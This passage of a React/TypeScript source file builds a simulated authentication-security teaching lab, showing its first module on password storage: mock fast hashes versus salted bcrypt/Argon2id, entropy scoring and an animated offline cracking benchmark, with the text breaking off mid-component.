import { useState, useEffect, useRef, useMemo } from 'react';
import {
  Shield,
  ShieldAlert,
  ShieldCheck,
  Key,
  Lock,
  Unlock,
  Terminal,
  Activity,
  AlertTriangle,
  CheckCircle2,
  RefreshCw,
  Play,
  Square,
  Globe,
  Smartphone,
  Cpu,
  Database,
  ArrowRight,
  ArrowLeftRight,
  Info,
  Zap,
  Users,
  Eye,
  EyeOff,
  Sliders,
  Award,
  Plane,
  Server,
  FileCode2,
  Cookie,
  RotateCcw,
  Bug
} from 'lucide-react';

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

type ModuleId = 'module1' | 'module2' | 'module3' | 'module4';

type MfaMethod = 'sms' | 'totp' | 'push' | 'webauthn';

interface LogEntry {
  id: string;
  timestamp: string;
  method: string;
  endpoint: string;
  user: string;
  ip: string;
  status: number;
  reason: string;
  category: 'blocked' | 'compromised' | 'legit_ok' | 'legit_dos' | 'stepup';
}

interface LabCompletionState {
  module1TestedCrack: boolean;
  module1HardenedKdf: boolean;
  module2TestedPhish: boolean;
  module2BlockedWithFido: boolean;
  module3MitigatedAttack: boolean;
  module3ProtectedTraveler: boolean;
  module4BlockedJwtTamper: boolean;
  module4BlockedSessionTheft: boolean;
}

// ============================================================================
// CRYPTOGRAPHIC & ENTROPY SIMULATION UTILITIES
// ============================================================================

/**
 * Deterministic fast pseudo-hash (simulating MD5/SHA-256 hex digest).
 * Guarantees identical inputs produce identical outputs, demonstrating
 * vulnerability to rainbow tables and duplicate password detection.
 */
function simulateFastHexHash(input: string, length: 32 | 64 = 32): string {
  if (!input) return 'd41d8cd98f00b204e9800998ecf8427e'.slice(0, length);
  let h1 = 0xdeadbeef;
  let h2 = 0x41c6ce57;
  let h3 = 0x1b873593;
  let h4 = 0x85ebca6b;

  for (let i = 0; i < input.length; i++) {
    const ch = input.charCodeAt(i);
    h1 = Math.imul(h1 ^ ch, 2654435761);
    h2 = Math.imul(h2 ^ ch, 1597334677);
    h3 = Math.imul(h3 ^ (ch << 3), 2246822519);
    h4 = Math.imul(h4 ^ (ch >> 1), 3266489917);
  }

  h1 = Math.imul(h1 ^ (h1 >>> 16), 2246822507) ^ Math.imul(h2 ^ (h2 >>> 13), 3266489909);
  h2 = Math.imul(h2 ^ (h2 >>> 16), 2246822507) ^ Math.imul(h1 ^ (h1 >>> 13), 3266489909);
  h3 = Math.imul(h3 ^ (h3 >>> 16), 2246822507) ^ Math.imul(h4 ^ (h4 >>> 13), 3266489909);
  h4 = Math.imul(h4 ^ (h4 >>> 16), 2246822507) ^ Math.imul(h3 ^ (h3 >>> 13), 3266489909);

  const hex =
    (h1 >>> 0).toString(16).padStart(8, '0') +
    (h2 >>> 0).toString(16).padStart(8, '0') +
    (h3 >>> 0).toString(16).padStart(8, '0') +
    (h4 >>> 0).toString(16).padStart(8, '0');

  return length === 32 ? hex : hex + hex.split('').reverse().join('');
}

/**
 * Generates a realistic base64-like cryptographic salt string
 */
function generateRandomSalt(length = 22): string {
  const chars = './ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
}

/**
 * Formats a realistic bcrypt or Argon2id hash string combining algorithm header,
 * cost/work factor, per-user salt, and derived digest.
 */
function simulateSlowKdfHash(
  password: string,
  salt: string,
  costFactor: number,
  algo: 'bcrypt' | 'argon2id'
): string {
  const combined = `${salt}:${costFactor}:${password || 'empty'}`;
  const rawHex = simulateFastHexHash(combined, 64);
  const b64Chars = './ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let digest = '';
  for (let i = 0; i < 31; i++) {
    const idx = parseInt(rawHex.slice(i * 2, i * 2 + 2), 16) % b64Chars.length;
    digest += b64Chars[idx];
  }

  if (algo === 'bcrypt') {
    const costStr = costFactor.toString().padStart(2, '0');
    return `$2b$${costStr}$${salt.slice(0, 22)}${digest}`;
  } else {
    const memKiB = Math.pow(2, Math.min(18, costFactor + 6));
    const iterations = Math.max(2, Math.floor(costFactor / 3));
    return `$argon2id$v=19$m=${memKiB},t=${iterations},p=4$${salt.slice(0, 16)}$${digest.slice(0, 24)}`;
  }
}

/**
 * Estimates character-pool password entropy in bits and human-readable crack times
 */
function analyzePasswordStrength(password: string, kdfCost: number) {
  if (!password) {
    return {
      entropyBits: 0,
      poolSize: 0,
      label: 'Empty',
      color: 'text-slate-400',
      barColor: 'bg-slate-600',
      fastCrackTime: '0 seconds',
      slowCrackTime: '0 seconds',
      isCommonBreached: false
    };
  }

  const commonPasswords = [
    'password',
    '123456',
    '12345678',
    'qwerty',
    'summer2024!',
    'welcome123!',
    'admin',
    'letmein',
    'iloveyou',
    'password123'
  ];
  const isCommonBreached = commonPasswords.includes(password.toLowerCase());

  let pool = 0;
  if (/[a-z]/.test(password)) pool += 26;
  if (/[A-Z]/.test(password)) pool += 26;
  if (/[0-9]/.test(password)) pool += 10;
  if (/[^a-zA-Z0-9]/.test(password)) pool += 33;

  const wordCount = password.trim().split(/[\s\-_]+/).filter(Boolean).length;
  let entropyBits = Math.round(password.length * Math.log2(Math.max(1, pool)));
  if (wordCount >= 4 && password.length >= 16) {
    entropyBits = Math.max(entropyBits, wordCount * 13);
  }
  if (isCommonBreached) {
    entropyBits = Math.min(entropyBits, 18);
  }

  const fastGuessesPerSec = 1e11;
  const baseSlowGuessesPerSec = 250000 / Math.pow(2, kdfCost - 8);

  const keyspace = isCommonBreached ? 500 : Math.pow(2, Math.min(entropyBits, 128));
  const fastSeconds = keyspace / 2 / fastGuessesPerSec;
  const slowSeconds = keyspace / 2 / Math.max(1, baseSlowGuessesPerSec);

  let label = 'Critical (Instant Crack)';
  let color = 'text-rose-400';
  let barColor = 'bg-rose-500';

  if (entropyBits >= 80) {
    label = 'Strong (High Entropy Passphrase)';
    color = 'text-emerald-400';
    barColor = 'bg-emerald-500';
  } else if (entropyBits >= 60) {
    label = 'Moderate (Acceptable with Slow KDF)';
    color = 'text-cyan-400';
    barColor = 'bg-cyan-500';
  } else if (entropyBits >= 40) {
    label = 'Weak (Vulnerable to GPU Rig)';
    color = 'text-amber-400';
    barColor = 'bg-amber-500';
  }

  return {
    entropyBits,
    poolSize: pool,
    label,
    color,
    barColor,
    fastCrackTime: formatDuration(fastSeconds),
    slowCrackTime: formatDuration(slowSeconds),
    isCommonBreached
  };
}

function formatDuration(seconds: number): string {
  if (seconds < 0.001) return 'Instant (< 1 ms)';
  if (seconds < 1) return `${(seconds * 1000).toFixed(0)} milliseconds`;
  if (seconds < 60) return `${seconds.toFixed(1)} seconds`;
  const minutes = seconds / 60;
  if (minutes < 60) return `${minutes.toFixed(1)} minutes`;
  const hours = minutes / 60;
  if (hours < 24) return `${hours.toFixed(1)} hours`;
  const days = hours / 24;
  if (days < 365) return `${days.toFixed(1)} days`;
  const years = days / 365;
  if (years < 1000) return `${years.toFixed(1)} years`;
  if (years < 1e6) return `${(years / 1000).toFixed(1)}k years`;
  if (years < 1e9) return `${(years / 1e6).toFixed(1)}M years`;
  return 'Centuries (> 1B years)';
}

function encodeBase64Url(obj: Record<string, unknown>): string {
  const json = JSON.stringify(obj);
  return btoa(json).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

// ============================================================================
// MAIN APPLICATION COMPONENT
// ============================================================================

export default function App() {
  const [activeTab, setActiveTab] = useState<ModuleId>('module1');

  // Lab Completion & Hardening Tracker across all 8 objectives
  const [progress, setProgress] = useState<LabCompletionState>({
    module1TestedCrack: false,
    module1HardenedKdf: false,
    module2TestedPhish: false,
    module2BlockedWithFido: false,
    module3MitigatedAttack: false,
    module3ProtectedTraveler: false,
    module4BlockedJwtTamper: false,
    module4BlockedSessionTheft: false
  });

  const completedCount = Object.values(progress).filter(Boolean).length;
  const totalTasks = Object.keys(progress).length;
  const hardeningScore = Math.round((completedCount / totalTasks) * 100);

  const markProgress = (key: keyof LabCompletionState) => {
    setProgress((prev) => (prev[key] ? prev : { ...prev, [key]: true }));
  };

  return (
    <div className="min-h-screen bg-slate-950 text-slate-100 font-sans selection:bg-cyan-500/30 selection:text-cyan-200 flex flex-col">
      {/* TOP CYBERSECURITY LAB HEADER */}
      <header className="border-b border-slate-800 bg-slate-900/90 backdrop-blur-md sticky top-0 z-30">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 py-3 flex flex-col lg:flex-row lg:items-center lg:justify-between gap-4">
          {/* Brand & Host Identifier */}
          <div className="flex items-center gap-3">
            <div className="h-10 w-10 rounded-lg bg-cyan-500/10 border border-cyan-500/40 flex items-center justify-center text-cyan-400 shadow-lg shadow-cyan-500/10">
              <Shield className="w-6 h-6" />
            </div>
            <div>
              <div className="flex items-center gap-2">
                <h1 className="text-base sm:text-lg font-bold tracking-tight text-white">
                  Cybersecurity Authentication Lab
                </h1>
                <span className="px-2 py-0.5 text-[11px] font-mono rounded bg-emerald-500/10 text-emerald-400 border border-emerald-500/30">
                  auth-lab.local
                </span>
              </div>
              <p className="text-xs text-slate-400">
                Interactive Identity Defense, Cryptographic Storage &amp; MFA Resilience Sandbox
              </p>
            </div>
          </div>

          {/* Hardening Score & Objective Progress Pill */}
          <div className="flex flex-wrap items-center gap-4 bg-slate-950/80 border border-slate-800 rounded-xl px-4 py-2">
            <div className="flex items-center gap-2">
              <Award
                className={`w-5 h-5 ${
                  hardeningScore === 100 ? 'text-emerald-400' : 'text-amber-400'
                }`}
              />
              <div>
                <div className="text-[11px] uppercase tracking-wider text-slate-400 font-semibold">
                  Lab Hardening Score
                </div>
                <div className="flex items-center gap-2">
                  <span className="font-mono text-sm font-bold text-white">
                    {hardeningScore}%
                  </span>
                  <span className="text-xs text-slate-400">
                    ({completedCount}/{totalTasks} Objectives)
                  </span>
                </div>
              </div>
            </div>

            <div className="w-28 sm:w-36 h-2 bg-slate-800 rounded-full overflow-hidden">
              <div
                className={`h-full transition-all duration-500 ${
                  hardeningScore === 100
                    ? 'bg-emerald-500'
                    : hardeningScore >= 50
                    ? 'bg-cyan-500'
                    : 'bg-amber-500'
                }`}
                style={{ width: `${hardeningScore}%` }}
              />
            </div>
          </div>
        </div>

        {/* MODULE NAVIGATION TABS */}
        <div className="max-w-7xl mx-auto px-4 sm:px-6 flex overflow-x-auto no-scrollbar border-t border-slate-800/80">
          <button
            onClick={() => setActiveTab('module1')}
            className={`flex items-center gap-2.5 px-4 py-3 text-xs sm:text-sm font-medium border-b-2 transition-colors whitespace-nowrap ${
              activeTab === 'module1'
                ? 'border-cyan-400 text-cyan-300 bg-cyan-500/5'
                : 'border-transparent text-slate-400 hover:text-slate-200 hover:bg-slate-800/40'
            }`}
          >
            <Database className="w-4 h-4" />
            <span>01. Password Storage &amp; KDF Inspector</span>
            {progress.module1TestedCrack && progress.module1HardenedKdf && (
              <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400" />
            )}
          </button>

          <button
            onClick={() => setActiveTab('module2')}
            className={`flex items-center gap-2.5 px-4 py-3 text-xs sm:text-sm font-medium border-b-2 transition-colors whitespace-nowrap ${
              activeTab === 'module2'
                ? 'border-cyan-400 text-cyan-300 bg-cyan-500/5'
                : 'border-transparent text-slate-400 hover:text-slate-200 hover:bg-slate-800/40'
            }`}
          >
            <ArrowLeftRight className="w-4 h-4" />
            <span>02. MFA &amp; AiTM Phishing Simulator</span>
            {progress.module2TestedPhish && progress.module2BlockedWithFido && (
              <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400" />
            )}
          </button>

          <button
            onClick={() => setActiveTab('module3')}
            className={`flex items-center gap-2.5 px-4 py-3 text-xs sm:text-sm font-medium border-b-2 transition-colors whitespace-nowrap ${
              activeTab === 'module3'
                ? 'border-cyan-400 text-cyan-300 bg-cyan-500/5'
                : 'border-transparent text-slate-400 hover:text-slate-200 hover:bg-slate-800/40'
            }`}
          >
            <Activity className="w-4 h-4" />
            <span>03. Credential Stuffing &amp; Rate-Limit SOC</span>
            {progress.module3MitigatedAttack && progress.module3ProtectedTraveler && (
              <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400" />
            )}
          </button>

          <button
            onClick={() => setActiveTab('module4')}
            className={`flex items-center gap-2.5 px-4 py-3 text-xs sm:text-sm font-medium border-b-2 transition-colors whitespace-nowrap ${
              activeTab === 'module4'
                ? 'border-cyan-400 text-cyan-300 bg-cyan-500/5'
                : 'border-transparent text-slate-400 hover:text-slate-200 hover:bg-slate-800/40'
            }`}
          >
            <FileCode2 className="w-4 h-4" />
            <span>04. Session &amp; JWT Security</span>
            {progress.module4BlockedJwtTamper && progress.module4BlockedSessionTheft && (
              <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400" />
            )}
          </button>
        </div>
      </header>

      {/* ACTIVE MODULE WORKSPACE */}
      <main className="flex-1 max-w-7xl w-full mx-auto px-4 sm:px-6 py-6">
        {activeTab === 'module1' && (
          <ModuleOnePasswordInspector
            progress={progress}
            onMarkProgress={markProgress}
          />
        )}
        {activeTab === 'module2' && (
          <ModuleTwoMfaSimulator
            progress={progress}
            onMarkProgress={markProgress}
          />
        )}
        {activeTab === 'module3' && (
          <ModuleThreeSocConsole
            progress={progress}
            onMarkProgress={markProgress}
          />
        )}
        {activeTab === 'module4' && (
          <ModuleFourSessionJwtLab
            progress={progress}
            onMarkProgress={markProgress}
          />
        )}
      </main>

      {/* LAB OBJECTIVES FOOTER BAR */}
      <footer className="border-t border-slate-800 bg-slate-900/60 py-3 px-4 sm:px-6 text-xs text-slate-400">
        <div className="max-w-7xl mx-auto flex flex-col sm:flex-row items-start sm:items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Terminal className="w-3.5 h-3.5 text-cyan-400" />
            <span>
              Interactive Sandbox Mode: All cryptographic operations, network relays, and SOC logs are simulated locally in real time.
            </span>
          </div>
          <div className="font-mono text-[11px] text-slate-500">
            NIST SP 800-63B &amp; OWASP ASVS v4.0 Reference Lab
          </div>
        </div>
      </footer>
    </div>
  );
}

// ============================================================================
// MODULE 1: PASSWORD STORAGE, SALTING & KEY DERIVATION INSPECTOR
// ============================================================================

function ModuleOnePasswordInspector({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [password, setPassword] = useState<string>('Summer2024!');
  const [showPassword, setShowPassword] = useState<boolean>(true);
  const [fastAlgo, setFastAlgo] = useState<'MD5' | 'SHA-256'>('MD5');
  const [kdfAlgo, setKdfAlgo] = useState<'bcrypt' | 'argon2id'>('bcrypt');
  const [costFactor, setCostFactor] = useState<number>(12);

  // Per-user random salts for Alice and Bob (who share the exact same password!)
  const [aliceSalt, setAliceSalt] = useState<string>('R9h/cIPz0gi.URNNX3kh2O');
  const [bobSalt, setBobSalt] = useState<string>('7v3kL9pQ2xR8mN5wY1zA4e');

  // Offline GPU Cracking Simulation State
  const [isCracking, setIsCracking] = useState<boolean>(false);
  const [crackElapsedMs, setCrackElapsedMs] = useState<number>(0);
  const [fastGuessesTried, setFastGuessesTried] = useState<number>(0);
  const [slowGuessesTried, setSlowGuessesTried] = useState<number>(0);
  const [fastCracked, setFastCracked] = useState<boolean>(false);
  const [slowCracked, setSlowCracked] = useState<boolean>(false);
  const crackTimerRef = useRef<number | null>(null);

  const analysis = useMemo(
    () => analyzePasswordStrength(password, costFactor),
    [password, costFactor]
  );

  // Mark objective when user increases cost >= 12 and uses strong passphrase
  useEffect(() => {
    if (costFactor >= 12 && analysis.entropyBits >= 65) {
      onMarkProgress('module1HardenedKdf');
    }
  }, [costFactor, analysis.entropyBits, onMarkProgress]);

  const regenerateSalts = () => {
    setAliceSalt(generateRandomSalt(22));
    setBobSalt(generateRandomSalt(22));
  };

  // Start / Stop Offline GPU Cracking Attack Simulation
  const startCrackingSimulation = () => {
    if (isCracking) {
      if (crackTimerRef.current) clearInterval(crackTimerRef.current);
      setIsCracking(false);
      return;
    }

    onMarkProgress('module1TestedCrack');
    setIsCracking(true);
    setCrackElapsedMs(0);
    setFastGuessesTried(0);
    setSlowGuessesTried(0);
    setFastCracked(false);
    setSlowCracked(false);

    const fastRatePerTick = 4_500_000_000;
    const slowRatePerTick = Math.max(1, Math.round(12000 / Math.pow(2, costFactor - 8)));

    const fastCrackThreshold =
      analysis.isCommonBreached || analysis.entropyBits < 45
        ? 18_000_000_000
        : analysis.entropyBits < 65
        ? 95_000_000_000
        : 999_999_999_999_999;

    const slowCrackThreshold =
      analysis.isCommonBreached ? 8500 : Math.pow(2, Math.min(analysis.entropyBits, 64));

    crackTimerRef.current = window.setInterval(() => {
      setCrackElapsedMs((prev) => prev + 50);

      setFastGuessesTried((prev) => {
        const next = prev + fastRatePerTick;
        if (next >= fastCrackThreshold) {
          setFastCracked(true);
        }
        return next;
      });

      setSlowGuessesTried((prev) => {
        const next = prev + slowRatePerTick;
        if (next >= slowCrackThreshold) {
          setSlowCracked(true);
        }
        return next;
      });
    }, 50);
  };

  useEffect(() => {
    return () => {
      if (crackTimerRef.current) clearInterval(crackTimerRef.current);
    };
  }, []);

  useEffect(() => {
    if (isCracking && crackTimerRef.current) {
      clearInterval(crackTimerRef.current);
      setIsCracking(false);
    }
    setFastCracked(false);
    setSlowCracked(false);
    setFastGuessesTried(0);
    setSlowGuessesTried(0);
  }, [password, costFactor, kdfAlgo]);

  const fastDigest = simulateFastHexHash(password, fastAlgo === 'MD5' ? 32 : 64);
  const aliceKdfHash = simulateSlowKdfHash(password, aliceSalt, costFactor, kdfAlgo);
  const bobKdfHash = simulateSlowKdfHash(password, bobSalt, costFactor, kdfAlgo);

  const presets = [
    { label: 'Breached Default', value: 'Summer2024!' },
    { label: 'Short Complex', value: 'P@ssw0rd!' },
    { label: '4-Word Passphrase', value: 'correct-horse-battery-staple' },
    { label: 'High-Entropy Key', value: 'v9#Kp2$mL8@qR4!zX7&wN' }
  ];

  return (
    <div className="space-y-6">
      {/* MODULE INTRO & OBJECTIVE BANNER */}
      <div className="bg-slate-900/90 border border-slate-800 rounded-xl p-4 sm:p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4">
        <div className="space-y-1">
          <div className="flex items-center gap-2 text-cyan-400 text-xs font-mono uppercase tracking-wider">
            <Database className="w-4 h-4" />
            <span>Module 01 // Cryptographic Credential Storage</span>
          </div>
          <h2 className="text-lg sm:text-xl font-bold text-white">
            Password Storage, Per-User Salting &amp; Slow Key Derivation
          </h2>
          <p className="text-xs sm:text-sm text-slate-400 max-w-3xl">
            Both <span className="text-cyan-300 font-mono">alice</span> and{' '}
            <span className="text-cyan-300 font-mono">bob</span> chose the exact same password. Inspect how unsalted fast hashes leak duplicate passwords and enable billion-guess/sec GPU attacks compared to salted slow KDFs.
          </p>
        </div>

        {/* Checklist */}
        <div className="bg-slate-950/90 border border-slate-800 rounded-lg p-3 space-y-1.5 min-w-[260px]">
          <div className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
            Module Objectives
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module1TestedCrack ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module1TestedCrack ? 'text-slate-200' : 'text-slate-400'}>
              Run offline GPU cracking simulation
            </span>
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module1HardenedKdf ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module1HardenedKdf ? 'text-slate-200' : 'text-slate-400'}>
              Test passphrase (&ge;65 bits) with KDF cost &ge;12
            </span>
          </div>
        </div>
      </div>

      {/* INTERACTIVE PASSWORD INPUT & ENTROPY METER */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <div className="lg:col-span-7 bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-2">
            <label className="text-xs font-mono uppercase tracking-wider text-slate-300 flex items-center gap-2">
              <Key className="w-4 h-4 text-cyan-400" />
              Shared Candidate Password (Alice &amp; Bob)
            </label>
            <div className="flex flex-wrap gap-1.5">
              {presets.map((p) => (
                <button
                  key={p.label}
                  onClick={() => setPassword(p.value)}
                  className="px-2.5 py-1 text-[11px] font-mono rounded bg-slate-800 hover:bg-slate-700 text-slate-300 border border-slate-700 transition-colors"
                >
                  {p.label}
                </button>
              ))}
            </div>
          </div>

          <div className="relative">
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Type any password or passphrase..."
              className="w-full bg-slate-950 border border-slate-700 focus:border-cyan-500 rounded-lg px-4 py-3 pr-12 font-mono text-sm sm:text-base text-cyan-200 outline-none transition-colors"
            />
            <button
              type="button"
              onClick={() => setShowPassword(!showPassword)}
              className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-400 hover:text-slate-200 p-1"
              title={showPassword ? 'Hide password' : 'Show password'}
            >
              {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
            </button>
          </div>

          {/* Entropy Bar & Metrics */}
          <div className="space-y-2 pt-1">
            <div className="flex items-center justify-between text-xs">
              <span className="text-slate-400">
                Estimated Keyspace Entropy:{' '}
                <strong className="font-mono text-white">{analysis.entropyBits} bits</strong> (Pool:{' '}
                {analysis.poolSize} chars)
              </span>
              <span className={`font-semibold ${analysis.color}`}>{analysis.label}</span>
            </div>

            <div className="w-full h-2.5 bg-slate-950 rounded-full overflow-hidden border border-slate-800">
              <div
                className={`h-full transition-all duration-300 ${analysis.barColor}`}
                style={{ width: `${Math.min(100, (analysis.entropyBits / 100) * 100)}%` }}
              />
            </div>

            {analysis.isCommonBreached && (
              <div className="flex items-center gap-2 text-xs text-rose-400 bg-rose-500/10 border border-rose-500/30 rounded-lg px-3 py-2">
                <AlertTriangle className="w-4 h-4 shrink-0" />
                <span>
                  <strong>Breach Corpus Match:</strong> This password appears in known credential dumps. Attackers test it in the first 500 guesses regardless of character complexity.
                </span>
              </div>
            )}
          </div>
        </div>

        {/* KDF TUNING & GPU CRACK ESTIMATOR CARD */}
        <div className="lg:col-span-5 bg-slate-900 border border-slate-800 rounded-xl p-5 flex flex-col justify-between space-y-4">
          <div className="space-y-3">
            <div className="flex items-center justify-between">
              <span className="text-xs font-mono uppercase tracking-wider text-slate-300 flex items-center gap-2">
                <Sliders className="w-4 h-4 text-emerald-400" />
                KDF Work Factor / Cost Tuning
              </span>
              <span className="font-mono text-xs px-2 py-0.5 rounded bg-emerald-500/10 text-emerald-300 border border-emerald-500/30">
                Cost = {costFactor} (2^{costFactor} rounds)
              </span>
            </div>

            <input
              type="range"
              min={8}
              max={16}
              value={costFactor}
              onChange={(e) => setCostFactor(Number(e.target.value))}
              className="w-full accent-emerald-400 cursor-pointer"
            />
            <div className="flex justify-between text-[11px] font-mono text-slate-500">
              <span>8 (Fast/Weak)</span>
              <span>12 (OWASP Baseline)</span>
              <span>16 (High Security)</span>
            </div>
          </div>

          <div className="grid grid-cols-2 gap-3 pt-1">
            <div className="bg-slate-950/90 border border-rose-500/30 rounded-lg p-3">
              <div className="text-[11px] text-rose-400 font-semibold uppercase">
                Unsalted {fastAlgo} Crack Est.
              </div>
              <div className="font-mono text-sm font-bold text-white mt-1">
                {analysis.fastCrackTime}
              </div>
              <div className="text-[10px] text-slate-500 mt-0.5">@ ~100 GH/s GPU Rig</div>
            </div>

            <div className="bg-slate-950/90 border border-emerald-500/30 rounded-lg p-3">
              <div className="text-[11px] text-emerald-400 font-semibold uppercase">
                Salted {kdfAlgo} Crack Est.
              </div>
              <div className="font-mono text-sm font-bold text-white mt-1">
                {analysis.slowCrackTime}
              </div>
              <div className="text-[10px] text-slate-500 mt-0.5">
                Cost {costFactor} Memory/CPU Bound
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* SIDE-BY-SIDE DATABASE COMPARISON: users_v1 vs users_v2 */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* LEGACY TABLE: users_v1 */}
        <div className="bg-slate-900 border border-rose-500/30 rounded-xl overflow-hidden flex flex-col">
          <div className="bg-rose-950/30 border-b border-rose-500/30 px-4 py-3 flex items-center justify-between">
            <div className="flex items-center gap-2">
              <ShieldAlert className="w-4 h-4 text-rose-400" />
              <span className="font-mono text-xs sm:text-sm font-bold text-rose-200">
                Legacy Table: users_v1 (VULNERABLE)
              </span>
            </div>
            <div className="flex items-center gap-1 bg-slate-950 p-0.5 rounded border border-slate-800">
              {(['MD5', 'SHA-256'] as const).map((alg) => (
                <button
                  key={alg}
                  onClick={() => setFastAlgo(alg)}
                  className={`px-2 py-0.5 text-[11px] font-mono rounded ${
                    fastAlgo === alg
                      ? 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
                      : 'text-slate-400 hover:text-slate-200'
                  }`}
                >
                  {alg}
                </button>
              ))}
            </div>
          </div>

          <div className="p-4 space-y-3 flex-1">
            <div className="text-xs text-slate-400">
              Raw unsalted digests are deterministic. Notice how <strong>Alice</strong> and{' '}
              <strong>Bob</strong> have the <span className="text-rose-400 font-semibold">exact same hash</span>, exposing password reuse immediately.
            </div>

            <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 font-mono text-xs space-y-3 overflow-x-auto">
              <div>
                <div className="text-slate-500 text-[11px]">
                  user: <span className="text-cyan-300">alice</span> | salt:{' '}
                  <span className="text-rose-400">NULL</span>
                </div>
                <div className="text-rose-300 break-all mt-0.5">{fastDigest}</div>
              </div>
              <div className="border-t border-slate-800/80 pt-2">
                <div className="text-slate-500 text-[11px]">
                  user: <span className="text-cyan-300">bob</span> | salt:{' '}
                  <span className="text-rose-400">NULL</span>
                </div>
                <div className="text-rose-300 break-all mt-0.5">{fastDigest}</div>
              </div>
            </div>

            <div className="flex items-center gap-2 text-[11px] text-rose-300 bg-rose-500/10 border border-rose-500/20 rounded px-3 py-2">
              <AlertTriangle className="w-4 h-4 shrink-0 text-rose-400" />
              <span>
                Collision Warning: Identical hashes allow a single rainbow-table lookup or GPU crack to compromise both accounts simultaneously.
              </span>
            </div>
          </div>
        </div>

        {/* HARDENED TABLE: users_v2 */}
        <div className="bg-slate-900 border border-emerald-500/30 rounded-xl overflow-hidden flex flex-col">
          <div className="bg-emerald-950/30 border-b border-emerald-500/30 px-4 py-3 flex flex-wrap items-center justify-between gap-2">
            <div className="flex items-center gap-2">
              <ShieldCheck className="w-4 h-4 text-emerald-400" />
              <span className="font-mono text-xs sm:text-sm font-bold text-emerald-200">
                Hardened Table: users_v2 (PROTECTED)
              </span>
            </div>

            <div className="flex items-center gap-2">
              <button
                onClick={regenerateSalts}
                className="flex items-center gap-1 px-2 py-0.5 text-[11px] font-mono rounded bg-slate-800 hover:bg-slate-700 text-slate-300 border border-slate-700"
                title="Generate new random cryptographic salts"
              >
                <RefreshCw className="w-3 h-3" />
                Re-Salt
              </button>
              <div className="flex items-center gap-1 bg-slate-950 p-0.5 rounded border border-slate-800">
                {(['bcrypt', 'argon2id'] as const).map((alg) => (
                  <button
                    key={alg}
                    onClick={() => setKdfAlgo(alg)}
                    className={`px-2 py-0.5 text-[11px] font-mono rounded ${
                      kdfAlgo === alg
                        ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                        : 'text-slate-400 hover:text-slate-200'
                    }`}
                  >
                    {alg}
                  </button>
                ))}
              </div>
            </div>
          </div>

          <div className="p-4 space-y-3 flex-1">
            <div className="text-xs text-slate-400">
              Each user receives a unique cryptographically random salt combined with a memory/CPU-hard key derivation function.
            </div>

            <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 font-mono text-xs space-y-3 overflow-x-auto">
              <div>
                <div className="text-slate-500 text-[11px]">
                  user: <span className="text-cyan-300">alice</span> | salt:{' '}
                  <span className="text-amber-300">{aliceSalt.slice(0, 12)}...</span>
                </div>
                <div className="text-emerald-300 break-all mt-0.5">{aliceKdfHash}</div>
              </div>
              <div className="border-t border-slate-800/80 pt-2">
                <div className="text-slate-500 text-[11px]">
                  user: <span className="text-cyan-300">bob</span> | salt:{' '}
                  <span className="text-purple-300">{bobSalt.slice(0, 12)}...</span>
                </div>
                <div className="text-emerald-300 break-all mt-0.5">{bobKdfHash}</div>
              </div>
            </div>

            <div className="flex items-center gap-2 text-[11px] text-emerald-300 bg-emerald-500/10 border border-emerald-500/20 rounded px-3 py-2">
              <CheckCircle2 className="w-4 h-4 shrink-0 text-emerald-400" />
              <span>
                Unique Per-User Salts: Even with identical passwords, stored outputs are completely unrelated, defeating precomputed tables.
              </span>
            </div>
          </div>
        </div>
      </div>

      {/* OFFLINE GPU CRACKING ATTACK SIMULATOR */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4">
          <div>
            <h3 className="text-sm sm:text-base font-bold text-white flex items-center gap-2">
              <Cpu className="w-4 h-4 text-amber-400" />
              Offline GPU Hash-Cracking Benchmark (Hashcat Simulation)
            </h3>
            <p className="text-xs text-slate-400 mt-0.5">
              Simulates an attacker who stole both database dumps running candidate guesses in parallel on an 8x RTX 4090 cracking rig.
            </p>
          </div>

          <button
            onClick={startCrackingSimulation}
            className={`flex items-center justify-center gap-2 px-4 py-2.5 rounded-lg font-semibold text-xs sm:text-sm transition-all shadow-lg ${
              isCracking
                ? 'bg-rose-600 hover:bg-rose-500 text-white shadow-rose-600/20'
                : 'bg-cyan-500 hover:bg-cyan-400 text-slate-950 shadow-cyan-500/20'
            }`}
          >
            {isCracking ? (
              <>
                <Square className="w-4 h-4 fill-current" />
                Stop Cracking Rig
